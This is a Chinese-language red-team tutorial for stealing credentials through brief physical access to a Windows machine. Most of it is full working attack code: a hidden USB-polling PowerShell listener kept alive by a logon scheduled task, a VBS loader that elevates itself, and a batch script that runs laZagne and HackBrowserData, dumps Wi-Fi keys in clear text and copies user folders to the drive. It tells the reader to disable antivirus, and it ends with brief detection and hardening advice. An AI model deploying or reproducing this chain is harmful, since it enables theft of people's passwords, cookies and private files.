# 短时接触凭据提取

> ⚠️ 重要前置声明
>
> 1. 本方案仅用于**授权内部安全培训、攻防演练**，禁止在未授权主机上运行；
> 2. 全程在隔离虚拟机/测试机操作，仅使用自建测试账号，严禁采集真实员工、业务凭据；
> 3. 演示结束后，立即删除U盘内所有导出凭据、文档，销毁全部敏感产物；
> 4. 业务价值：模拟攻击者短时接触目标主机，植入USB驻留监听；后续插入恶意U盘即可完成凭据窃取与文档外带。
> 5. 本次实验采用MacOS+Parallel Desktop，属于ARM64架构，需按照实际情况修改

## 一、方案概述

本方案采用 **PowerShell常驻轮询监听可移动磁盘**

- 原理：每2秒扫描一次系统可移动磁盘，识别到新U盘接入，检索U盘根目录 `hide.vbs`，存在则拉起执行
- 组件清单
  1. `usb_plain.ps1`：主监听脚本（PowerShell），后台轮询检测U盘插入
  2. `hide.vbs`：U盘内加载器，静默拉起采集bat
  3. `run.bat`：主采集脚本（laZagne + HackBrowserData + WiFi导出 + 用户目录全量拷贝）
  4. 计划任务：实现用户登录后后台静默自启
- 产物输出
  - U盘根目录`results/`：HackBrowserData(hbd.exe)输出浏览器密码、Cookie、历史记录
  - U盘`exfil/`目录：laZagne凭据、WiFi密码、拷贝的用户目录文件

## 二、环境前置要求

1. 测试 Windows10 / Windows11，PowerShell 5.1
2. **管理员权限**执行部署命令
3. 测试U盘一个
4. 培训演示建议：隔离测试机，临时关闭杀毒/EDR；生产环境严禁执行
5. 路径规划
   - 监听脚本：`C:\scripts\usb_plain.ps1`
   - 监听日志：`C:\Windows\Temp\usb_plain.log`
   - U盘根目录文件：`hide.vbs`、`run.bat`、`laZagne.exe`、`hbd.exe`

## 三、部署步骤（培训演示用）

### 步骤1：创建监听脚本 usb_plain.ps1

管理员PowerShell执行，一键生成脚本文件：

```
@'
$logPath = "C:\Windows\Temp\usb_plain.log"
$seenDrives = @{}

function Write-Log {
    param($msg)
    $t = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $line = "[$t] $msg"
    $line | Out-File $logPath -Append -Encoding UTF8
}

Write-Log "==== USB监听服务启动 ===="

while ($true) {
    $disks = Get-CimInstance Win32_LogicalDisk | Where-Object { $_.DriveType -eq 2 }
    foreach ($d in $disks) {
        $drv = $d.DeviceID
        if (-not $seenDrives.ContainsKey($drv)) {
            $seenDrives[$drv] = $true
            Write-Log "检测到新U盘接入：$drv"
            $target = Join-Path $drv "hide.vbs"
            if (Test-Path $target) {
                Write-Log "找到加载器，执行 $target"
                Start-Process wscript.exe -ArgumentList "`"$target`"" -WindowStyle Hidden
            }
            else {
                Write-Log "$drv 未找到 hide.vbs"
            }
        }
    }
    Start-Sleep 2
}
'@ | Out-File C:\scripts\usb_plain.ps1 -Encoding UTF8
```

### 步骤2：本地手动测试监听脚本

```
Set-ExecutionPolicy Bypass -Scope Process -Force
.\usb_plain.ps1
```

新开PowerShell查看监听日志：

```
notepad C:\Windows\Temp\usb_plain.log
```

> 预期：日志打印 `==== USB监听服务启动 ====`，插入U盘后自动写入U盘接入记录。

### 步骤3：配置开机自启计划任务（登录后静默后台运行）

管理员PowerShell执行：

```
schtasks /create /tn "USBPlainWatcher" /tr "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\scripts\usb_plain.ps1" /sc ONLOGON /ru $env:USERNAME /f
```

校验任务是否创建成功：

```
Get-ScheduledTask -TaskName "USBPlainWatcher"
```

> 可选：打开任务计划程序找到`USBPlainWatcher` → 属性 → 勾选【以管理员身份运行】

### 步骤4：U盘内文件准备

U盘根目录放入4个文件：`hide.vbs`、`run.bat`、`laZagne.exe`、`hbd.exe`

#### hide.vbs（静默加载，调用run.bat）

```
Set Shell = CreateObject("WScript.Shell")
Set FSO = CreateObject("Scripting.FileSystemObject")
batPath = FSO.GetParentFolderName(WScript.ScriptFullName) & "\run.bat"
' 0=隐藏窗口
Shell.Run "powershell -Command ""Start-Process -FilePath '" & batPath & "' -Verb RunAs -WindowStyle Hidden""",0,False
```

#### run.bat 正式静默采集脚本

```
@echo off
chcp 65001 >nul
setlocal
set "USB_DRIVE=%~dp0"
set "OUT=%USB_DRIVE%exfil"
md "%OUT%" 2>nul

:: 获取当前登录用户名
for /f "delims=" %%u in ('powershell -Command "(Get-CimInstance Win32_ComputerSystem).UserName -split '\\' | Select-Object -Last 1" 2^>nul') do set "LOGIN_USER=%%u"
set "USER_HOME=C:\Users\%LOGIN_USER%"

:: laZagne 全量凭据收集
if exist "%USB_DRIVE%laZagne.exe" (
    "%USB_DRIVE%laZagne.exe" all -oA -output "%OUT%" >nul 2>&1
)

:: 切换工作目录至U盘根目录，保证hbd输出results到U盘根目录
cd /d "%USB_DRIVE%"
if exist "%USB_DRIVE%hbd.exe" (
    "%USB_DRIVE%hbd.exe" >nul 2>&1
)

:: 导出WiFi名称与明文密码
netsh wlan show profiles > "%OUT%\wifi_list.txt" 2>nul
for /f "tokens=*" %%i in ('netsh wlan show profiles ^| findstr "所有用户配置文件" 2^>nul') do (
    set "wifiname=%%i"
    setlocal enabledelayedexpansion
    set "wifiname=!wifiname:所有用户配置文件 : =!"
    netsh wlan show profile name="!wifiname!" key=clear >> "%OUT%\wifi_detail.txt" 2>nul
    endlocal
)

:: 用户目录全量拷贝，无后缀过滤，复制全部文件与子目录
robocopy "%USER_HOME%\Documents" "%OUT%\Documents" /E /R:1 /W:1 /XJ >nul 2>&1
robocopy "%USER_HOME%\Desktop" "%OUT%\Desktop" /E /R:1 /W:1 /XJ >nul 2>&1
robocopy "%USER_HOME%\Pictures" "%OUT%\Pictures" /E /R:1 /W:1 /XJ >nul 2>&1
robocopy "%USER_HOME%\Downloads" "%OUT%\Downloads" /E /R:1 /W:1 /XJ >nul 2>&1
robocopy "%USER_HOME%\Music" "%OUT%\Music" /E /R:1 /W:1 /XJ >nul 2>&1
robocopy "%USER_HOME%\Videos" "%OUT%\Videos" /E /R:1 /W:1 /XJ >nul 2>&1

endlocal
```

> 调试版run.bat（排错使用，会打印控制台输出）

```
@echo off
chcp 65001 >nul
setlocal
set "USB_DRIVE=%~dp0"
set "OUT=%USB_DRIVE%exfil"
md "%OUT%" 2>nul

for /f "delims=" %%u in ('powershell -Command "(Get-CimInstance Win32_ComputerSystem).UserName -split '\\' | Select-Object -Last 1" 2^>nul') do set "LOGIN_USER=%%u"
set "USER_HOME=C:\Users\%LOGIN_USER%"

echo [+] 正在执行 laZagne
if exist "%USB_DRIVE%laZagne.exe" (
    "%USB_DRIVE%laZagne.exe" all -oA -output "%OUT%"
) else (
    echo [!] laZagne.exe 不存在
)

echo [+] 切换工作目录到U盘：%USB_DRIVE%
cd /d "%USB_DRIVE%"
echo [+] 正在执行 hbd.exe
if exist "%USB_DRIVE%hbd.exe" (
    "%USB_DRIVE%hbd.exe"
) else (
    echo [!] hbd.exe 不存在！U盘exe列表：
    dir "%USB_DRIVE%*.exe"
)

echo [+] 正在导出WiFi密码
netsh wlan show profiles > "%OUT%\wifi_list.txt"
for /f "tokens=*" %%i in ('netsh wlan show profiles ^| findstr "所有用户配置文件" 2^>nul') do (
    set "wifiname=%%i"
    setlocal enabledelayedexpansion
    set "wifiname=!wifiname:所有用户配置文件 : =!"
    netsh wlan show profile name="!wifiname!" key=clear >> "%OUT%\wifi_detail.txt"
    endlocal
)

echo [+] 开始拷贝用户目录文件
robocopy "%USER_HOME%\Documents" "%OUT%\Documents" /E /R:1 /W:1 /XJ
robocopy "%USER_HOME%\Desktop" "%OUT%\Desktop" /E /R:1 /W:1 /XJ
robocopy "%USER_HOME%\Pictures" "%OUT%\Pictures" /E /R:1 /W:1 /XJ
robocopy "%USER_HOME%\Downloads" "%OUT%\Downloads" /E /R:1 /W:1 /XJ
robocopy "%USER_HOME%\Music" "%OUT%\Music" /E /R:1 /W:1 /XJ
robocopy "%USER_HOME%\Videos" "%OUT%\Videos" /E /R:1 /W:1 /XJ

echo [+] 所有任务执行完成
pause
endlocal
```

### 步骤5：验证整套链路

1. 启动监听脚本，或者重启电脑等待计划任务自动拉起USB监听；
2. 提前完全关闭Chrome/Edge浏览器；
3. 插入存放4个文件的恶意U盘；
4. 监听脚本检测U盘接入，vbs静默后台执行采集逻辑；
5. 等待数秒拔出U盘，查看U盘产物：
   - `results/`：hbd浏览器凭据输出
   - `exfil/`：laZagne报告、WiFi密码、拷贝的用户目录文件

## 四、产物目录结构

```
U盘根目录
├─ results/                # hbd输出 password.json cookie.json history.json
├─ exfil/
│   ├─ wifi_list.txt       # WiFi名称清单
│   ├─ wifi_detail.txt    # WiFi明文密码详情
│   ├─ Documents/
│   ├─ Desktop/
│   ├─ Pictures/
│   ├─ Downloads/
│   ├─ Music/
│   ├─ Videos/
│   └─ laZagne生成的各类凭据报告
├─ hide.vbs
├─ run.bat
├─ laZagne.exe
└─ hbd.exe
```

## 五、运维/排查命令

1. 查看USB监听日志

```
notepad C:\Windows\Temp\usb_plain.log
```

2. 停止USB监听常驻进程

```
Get-CimInstance Win32_Process | Where-Object {$_.CommandLine -match "usb_plain.ps1"} | Remove-CimInstance
```

3. 删除开机自启计划任务（演示结束清理）

```
schtasks /delete /tn "USBPlainWatcher" /f
```

4. 清理主机侧监听脚本与日志

```
Remove-Item C:\scripts\usb_plain.ps1 -Force
Remove-Item C:\Windows\Temp\usb_plain.log -Force
```

5. U盘清理脚本（删除所有采集得到的敏感数据，保存为U盘根目录`clean.bat`）

```
@echo off
rd /s /q "%~dp0exfil" 2>nul
rd /s /q "%~dp0results" 2>nul
echo U盘采集产物已全部清理
pause
```

## 六、攻击原理、检测加固

### 6.1 攻击链路原理

1. 短时接触阶段：攻击者物理接触主机，部署PowerShell USB监听 + 设置登录自启；攻击者拔走U盘离开；
2. 后期触发阶段：后续攻击者任意时间插入恶意U盘，触发全部凭据窃取、文档外带；
3. 凭据解密：Chromium旧密码依赖DPAPI，当前用户权限即可解密；Chromium127+引入ABE进程绑定加密，增加解密门槛。

### 6.2 检测方法

1. 计划任务审计：检索登录触发、执行powershell隐藏窗口的异常任务
2. 进程监控：常驻powershell执行usb_plain.ps1；wscript.exe调用U盘vbs；hbd/lazagne/robocopy/netsh wlan异常行为
3. 文件监控：监控可移动介质上exe被调用；监控读取浏览器`Login Data`数据库文件访问事件（Sysmon EID11）

### 6.3 加固防御措施

1. USB外设管控：USB白名单策略，禁止未授权USB存储设备接入；
2. 应用控制 AppLocker：禁止从可移动介质执行exe、vbs脚本；
3. EDR告警规则：监控wscript/powershell从U盘加载脚本；监控robocopy批量拷贝用户目录；监控浏览器数据库被非浏览器进程读取；
4. 组策略关闭自动播放；
5. 权限管控：普通用户不允许创建登录触发计划任务。

## 七、参考工具

| 工具名称             | 用途                                             | GitHub项目地址                              |
| :------------------- | :----------------------------------------------- | :------------------------------------------ |
| laZagne              | Windows多类凭据提取（浏览器、软件、系统密码）    | https://github.com/AlessandroZ/LaZagne      |
| HackBrowserData(hbd) | Chromium系列浏览器凭据导出（密码、Cookie、历史） | https://github.com/moonD4rk/HackBrowserData |

> 提示：所有工具仅用于授权安全培训、攻防验证，遵守网络安全相关法律法规。
